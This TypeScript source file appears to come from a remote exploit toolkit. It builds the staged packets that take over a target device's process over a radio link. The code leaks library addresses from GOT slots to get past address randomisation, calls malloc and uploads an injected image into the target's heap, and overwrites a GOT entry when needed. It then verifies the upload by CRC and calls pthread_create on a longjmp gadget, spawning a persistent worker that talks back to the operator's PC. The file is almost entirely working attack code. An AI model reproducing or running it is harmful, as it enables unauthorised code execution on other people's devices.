/**
 * The serve-hold bootstrap sequence, eleven ACKs: malloc the arena, read the
 * sdk base, three upload chunks, check the GOT slot, `QueryMemory` the sdk,
 * CRC the sdk, verify the image CRC, zero the RESUME slot, then
 * `pthread_create`. Only the build/reply dispatch is here; the timer, retry
 * and spray state machine belongs to whatever drives this over a radio.
 *
 * Each `build*Step` function returns the ACK(s) for one stage; each
 * `parse*Reply` function decodes and checks that stage's reply. The caller
 * (another package) is responsible for firing ACKs in `SERVE_HOLD_STAGE_ORDER`,
 * waiting for replies where `expectsReply` is true, retrying
 * `SERVE_HOLD_RETRYABLE_STAGES` on timeout, and NEVER retransmitting
 * `pthread_create` (a lost reply there still means a worker was spawned; a
 * second spawn would collide on `loopPort` and overwrite `fdSlot`).
 */

import {
  MAIN_G_RET,
  MAIN_MALLOC_BODY,
  SDK_CRC32_VA,
  SDK_LONGJMP_BODY_VA,
  SDK_MEMCPY_VA,
  SDK_MEMMOVE_VA,
  SDK_PTHREAD_CREATE_VA,
  SDK_QUERY_MEMORY_VA,
} from '../violet/index.ts';
import {
  ARENA_SIZE,
  GREETING_GOT_OFFSET_FROM_MAIN,
  GREETING_MEMCPY_GOT_OFFSET_FROM_MAIN,
  GREETING_SDK_CRC32,
  GREETING_SDK_TEXT_SIZE,
  IMAGE_BASE_OFF,
  IMAGE_LEN,
  JENTRY_OFF,
  PTHREAD_T_SLOT_OFF,
  RESUME_CTX_BYTES,
  RESUME_CTX_OFF,
} from '../serve/index.ts';
import { buildCommandOneshot } from './command.ts';
import { buildPoke } from './bootstrap.ts';
import type { AckBuilderKwargs } from './overflow.ts';
import { buildServeImage, type BuiltServeImage } from './serve-image.ts';
import { buildUploadRecvGate, UPLOAD_WAIT_NS_DEFAULT } from './recv-gate.ts';

export type BootstrapStageName =
  | 'malloc'
  | 'sdkpeek'
  | 'upload_image'
  | 'check_got'
  | 'fix_got'
  | 'query_sdk'
  | 'crc_sdk'
  | 'check_image_crc'
  | 'zero_resume'
  | 'pthread_create';

/** The order the host fires stages in (`fix_got` is a conditional detour
 * between `check_got` and `query_sdk`, taken only when the GOT slot read
 * back wrong). */
export const SERVE_HOLD_STAGE_ORDER: readonly BootstrapStageName[] = [
  'malloc', 'sdkpeek', 'upload_image', 'check_got', 'query_sdk', 'crc_sdk',
  'check_image_crc', 'zero_resume', 'pthread_create',
];

/** Stages the host may retransmit (on a reply timeout) without any side
 * effect worse than running the same read-only/idempotent ACK twice. */
export const SERVE_HOLD_RETRYABLE_STAGES: ReadonlySet<BootstrapStageName> = new Set([
  'malloc', 'sdkpeek', 'check_got', 'query_sdk', 'crc_sdk', 'check_image_crc',
]);

/** Stages with no UDP reply to wait for: the host advances as soon as it has
 * fired the ACK(s). */
export const SERVE_HOLD_FIRE_AND_FORGET_STAGES: ReadonlySet<BootstrapStageName> = new Set([
  'upload_image', 'fix_got', 'zero_resume',
]);

export const SERVE_HOLD_UPLOAD_CHUNKS = 3;
export const SERVE_HOLD_UPLOAD_CHUNK_BYTES = IMAGE_LEN / SERVE_HOLD_UPLOAD_CHUNKS;

function u64(view: DataView): bigint {
  return view.getBigUint64(0, true);
}

function requireLen(reply: Uint8Array, min: number, what: string): DataView {
  if (reply.length < min) throw new RangeError(`${what} reply too short: ${reply.length} B (need >= ${min})`);
  return new DataView(reply.buffer, reply.byteOffset, reply.byteLength);
}

// --- 1. malloc ---------------------------------------------------------

/** `malloc(size) -> P`: one self-contained oneshot ACK; the reply's 8 bytes
 * are the returned pointer. */
export function buildMallocStep(mainBase: bigint, pcIp: string, replyPort: number, size: number = ARENA_SIZE): AckBuilderKwargs {
  const { kwargs } = buildCommandOneshot(mainBase, pcIp, replyPort, BigInt(MAIN_MALLOC_BODY), [BigInt(size)]);
  return kwargs;
}

/** Parses the malloc reply; throws unless the pointer is positive and
 * 16-aligned. A fresh malloc arena is not zeroed, but it must still be a
 * real, aligned heap address before anything else can trust it. */
export function parseMallocReply(reply: Uint8Array): bigint {
  const pointer = u64(requireLen(reply, 8, 'malloc'));
  if (pointer === 0n || pointer % 16n !== 0n) {
    throw new RangeError(`malloc returned an invalid pointer 0x${pointer.toString(16)}`);
  }
  return pointer;
}

// --- 2. sdkpeek ----------------------------------------------------------

/** Peeks main's memcpy GOT slot; the resolved value is `sdk_base + SDK_MEMCPY_VA`. */
export function buildSdkpeekStep(mainBase: bigint, pcIp: string, replyPort: number): AckBuilderKwargs {
  const { kwargs } = buildCommandOneshot(mainBase, pcIp, replyPort, BigInt(MAIN_G_RET), [], {
    sendAddr: mainBase + BigInt(GREETING_MEMCPY_GOT_OFFSET_FROM_MAIN),
    sendLen: 8,
  });
  return kwargs;
}

/** `sdk_base = got_value - SDK_MEMCPY_VA`; throws unless that is positive and
 * 4 KiB-aligned (every sdk-relative offset in this package assumes that). */
export function parseSdkpeekReply(reply: Uint8Array): bigint {
  const value = u64(requireLen(reply, 8, 'sdkpeek'));
  if (value === 0n) throw new RangeError('main memcpy GOT slot read back zero');
  const sdkBase = (value - BigInt(SDK_MEMCPY_VA)) & ((1n << 64n) - 1n);
  if (sdkBase === 0n || sdkBase % 0x1000n !== 0n) {
    throw new RangeError(`derived sdk_base 0x${sdkBase.toString(16)} is not positive and 4 KiB-aligned`);
  }
  return sdkBase;
}

// --- 3. upload_image (3 Recv-uploader ACKs) ------------------------------

export interface UploadChunkStep {
  readonly chunkIndex: number;
  readonly chunkCount: number;
  readonly bindPort: number;
  readonly destAddr: bigint;
  readonly chunk: Uint8Array;
  readonly kwargs: AckBuilderKwargs;
}

export interface UploadImageSteps {
  /** The built image (bytes, CRC, chains, jmp_bufs) every upload chunk is
   * sliced from, and whose `imageCrc` the `check_image_crc` step verifies
   * against. */
  readonly image: BuiltServeImage;
  readonly steps: readonly UploadChunkStep[];
}

/** Builds the resident image for `pointer`/`sdkBase` and the 3 Recv-uploader
 * ACK entries (960 B chunks) that install it, each binding `loopPort`,
 * sleeping `waitNs`, and nonblocking-`Recv`-ing its chunk straight into
 * `pointer + IMAGE_BASE_OFF + offset`. The caller sprays each chunk over UDP
 * at `loopPort` while the matching ACK's bind/Recv window is live. */
export function buildUploadImageSteps(
  mainBase: bigint,
  sdkBase: bigint,
  pointer: bigint,
  pcIp: string,
  loopPort: number,
  replyPort: number,
  waitNs: number = UPLOAD_WAIT_NS_DEFAULT,
): UploadImageSteps {
  const image = buildServeImage(mainBase, sdkBase, pointer, pcIp, loopPort, replyPort);
  const steps: UploadChunkStep[] = [];
  for (let index = 0; index < SERVE_HOLD_UPLOAD_CHUNKS; index++) {
    const offset = index * SERVE_HOLD_UPLOAD_CHUNK_BYTES;
    const chunk = image.image.subarray(offset, offset + SERVE_HOLD_UPLOAD_CHUNK_BYTES);
    const destAddr = pointer + BigInt(IMAGE_BASE_OFF) + BigInt(offset);
    const kwargs = buildUploadRecvGate(mainBase, sdkBase, {
      bindPort: loopPort,
      destAddr,
      recvLen: chunk.length,
      waitNs,
    });
    steps.push({ chunkIndex: index, chunkCount: SERVE_HOLD_UPLOAD_CHUNKS, bindPort: loopPort, destAddr, chunk, kwargs });
  }
  return { image, steps };
}

// --- 4. check_got (+ conditional fix_got) --------------------------------

/** Peeks main's memmove GOT slot; expected to already read `sdk_base + SDK_MEMMOVE_VA`. */
export function buildCheckGotStep(mainBase: bigint, pcIp: string, replyPort: number): AckBuilderKwargs {
  const { kwargs } = buildCommandOneshot(mainBase, pcIp, replyPort, BigInt(MAIN_G_RET), [], {
    sendAddr: mainBase + BigInt(GREETING_GOT_OFFSET_FROM_MAIN),
    sendLen: 8,
  });
  return kwargs;
}

export interface CheckGotResult {
  readonly value: bigint;
  readonly expected: bigint;
  readonly ok: boolean;
}

export function parseCheckGotReply(reply: Uint8Array, sdkBase: bigint): CheckGotResult {
  const value = u64(requireLen(reply, 8, 'check_got'));
  const expected = (sdkBase + BigInt(SDK_MEMMOVE_VA)) & ((1n << 64n) - 1n);
  return { value, expected, ok: value === expected };
}

/** Lazy-bind insurance: pokes the memmove GOT slot directly, once, only if
 * `check_got` read back wrong. Fire-and-forget; the caller re-fires
 * `check_got` afterward. */
export function buildFixGotStep(mainBase: bigint, sdkBase: bigint): readonly AckBuilderKwargs[] {
  const data = new Uint8Array(8);
  new DataView(data.buffer).setBigUint64(0, (sdkBase + BigInt(SDK_MEMMOVE_VA)) & ((1n << 64n) - 1n), true);
  return buildPoke(mainBase, mainBase + BigInt(GREETING_GOT_OFFSET_FROM_MAIN), data);
}

// --- 5. query_sdk ---------------------------------------------------------

/** Output buffers for `QueryMemory`'s reply, placed early in the arena
 * (below the resident image at `IMAGE_BASE_OFF`). */
export const QUERY_ARENA_OUT_INFO_OFF = 0x1000;
export const QUERY_ARENA_OUT_SCRATCH_OFF = 0x2000;
export const QUERY_ARENA_REPLY_LEN = 0x40;

export interface QueryMemoryRecord {
  readonly address: bigint;
  readonly size: bigint;
  readonly type: number;
  readonly attributes: number;
  readonly permissions: number;
  readonly ipcReferences: number;
  readonly deviceReferences: number;
}

/** `QueryMemory(address=sdkBase)`, with its output buffers at
 * `pointer+QUERY_ARENA_OUT_INFO_OFF`/`+QUERY_ARENA_OUT_SCRATCH_OFF` (review
 * fix #1: querying the sdk itself, not the arena, while keeping the output
 * buffers in the arena). */
export function buildQuerySdkStep(mainBase: bigint, pointer: bigint, sdkBase: bigint, pcIp: string, replyPort: number): AckBuilderKwargs {
  const outInfo = pointer + BigInt(QUERY_ARENA_OUT_INFO_OFF);
  const outScratch = pointer + BigInt(QUERY_ARENA_OUT_SCRATCH_OFF);
  const { kwargs } = buildCommandOneshot(
    mainBase, pcIp, replyPort, sdkBase + BigInt(SDK_QUERY_MEMORY_VA),
    [outInfo, outScratch, sdkBase, 0n],
    { sendAddr: outInfo, sendLen: QUERY_ARENA_REPLY_LEN, fnAbsolute: true },
  );
  return kwargs;
}

/** Decodes the 36-byte `MemoryInfo` record at the start of the reply. */
export function parseQueryMemoryRecord(reply: Uint8Array): QueryMemoryRecord {
  const view = requireLen(reply, 36, 'query_sdk');
  return {
    address: view.getBigUint64(0, true),
    size: view.getBigUint64(8, true),
    type: view.getUint32(16, true),
    attributes: view.getUint32(20, true),
    permissions: view.getUint32(24, true),
    ipcReferences: view.getUint32(28, true),
    deviceReferences: view.getUint32(32, true),
  };
}

/** Exact-match check — never a tolerance; if a reading is noisy, take the
 * pair again. The sdk
 * region must be reported at `sdkBase`, `GREETING_SDK_TEXT_SIZE` bytes,
 * `type=3`, `permissions=5`, `attributes=0` — the same qualify check the
 * live engine runs before it ever spawns a worker. */
export function checkQuerySdkRecord(record: QueryMemoryRecord, sdkBase: bigint): boolean {
  return (
    record.address === sdkBase &&
    record.size === BigInt(GREETING_SDK_TEXT_SIZE) &&
    record.type === 3 &&
    record.permissions === 5 &&
    record.attributes === 0
  );
}

// --- 6. crc_sdk / 7. check_image_crc (same oneshot shape) ----------------

/** `crc32(0, sdkBase, GREETING_SDK_TEXT_SIZE)`, expected `GREETING_SDK_CRC32`. */
export function buildCrcSdkStep(mainBase: bigint, sdkBase: bigint, pcIp: string, replyPort: number): AckBuilderKwargs {
  const { kwargs } = buildCommandOneshot(
    mainBase, pcIp, replyPort, sdkBase + BigInt(SDK_CRC32_VA),
    [0n, sdkBase, BigInt(GREETING_SDK_TEXT_SIZE), 0n], { fnAbsolute: true },
  );
  return kwargs;
}

export function parseCrc32Reply(reply: Uint8Array): bigint {
  return u64(requireLen(reply, 8, 'crc32'));
}

/** `crc32(0, pointer+IMAGE_BASE_OFF, IMAGE_LEN)`, expected `expectedCrc`
 * (`buildServeImage`'s own `imageCrc`, computed by the host before any ACK is
 * sent). A mismatch aborts the spawn. */
export function buildCheckImageCrcStep(mainBase: bigint, sdkBase: bigint, pointer: bigint, pcIp: string, replyPort: number): AckBuilderKwargs {
  const { kwargs } = buildCommandOneshot(
    mainBase, pcIp, replyPort, sdkBase + BigInt(SDK_CRC32_VA),
    [0n, pointer + BigInt(IMAGE_BASE_OFF), BigInt(IMAGE_LEN), 0n], { fnAbsolute: true },
  );
  return kwargs;
}

// --- 8. zero_resume -------------------------------------------------------

/** Zeros the 0xB0-byte resident-VM RESUME slot (`pointer+RESUME_CTX_OFF`): a
 * fresh `malloc` arena is not zeroed, and the engine's `verifyResumeContract`
 * treats the slot as "unstaged" only when every byte is zero. Fire-and-forget; must
 * fit in exactly one self-contained poke ACK. */
export function buildZeroResumeStep(mainBase: bigint, pointer: bigint): readonly AckBuilderKwargs[] {
  const dest = pointer + BigInt(RESUME_CTX_OFF);
  const data = new Uint8Array(RESUME_CTX_BYTES);
  const kws = buildPoke(mainBase, dest, data);
  if (kws.length !== 1) throw new RangeError(`RESUME-slot zeroing must fit in one self-contained poke ACK, got ${kws.length}`);
  return kws;
}

// --- 9. pthread_create (NEVER retransmitted) ------------------------------

/** `pthread_create(&pointer+PTHREAD_T_SLOT_OFF, 0, sdk+SDK_LONGJMP_BODY_VA,
 * pointer+JENTRY_OFF)`: spawns the worker. Workers outlive the PC run, so
 * this stage is never retransmitted —
 * a lost reply still means a worker was spawned, and a second spawn would
 * collide on `loopPort` and overwrite `fdSlot`. */
export function buildPthreadCreateStep(mainBase: bigint, sdkBase: bigint, pointer: bigint, pcIp: string, replyPort: number): AckBuilderKwargs {
  const { kwargs } = buildCommandOneshot(
    mainBase, pcIp, replyPort, sdkBase + BigInt(SDK_PTHREAD_CREATE_VA),
    [pointer + BigInt(PTHREAD_T_SLOT_OFF), 0n, sdkBase + BigInt(SDK_LONGJMP_BODY_VA), pointer + BigInt(JENTRY_OFF)],
    { fnAbsolute: true },
  );
  return kwargs;
}

export interface PthreadCreateResult {
  readonly result: bigint;
  readonly ok: boolean;
}

/** `result === 0` means the worker was spawned (SETUP will bind `loopPort`
 * once, `SendTo` the `LPUP` marker, then WAIT blocks in its first `Recv`);
 * any other value is the negated errno `pthread_create` returned. */
export function parsePthreadCreateReply(reply: Uint8Array): PthreadCreateResult {
  const view = requireLen(reply, 8, 'pthread_create');
  const result = view.getBigInt64(0, true);
  return { result, ok: result === 0n };
}
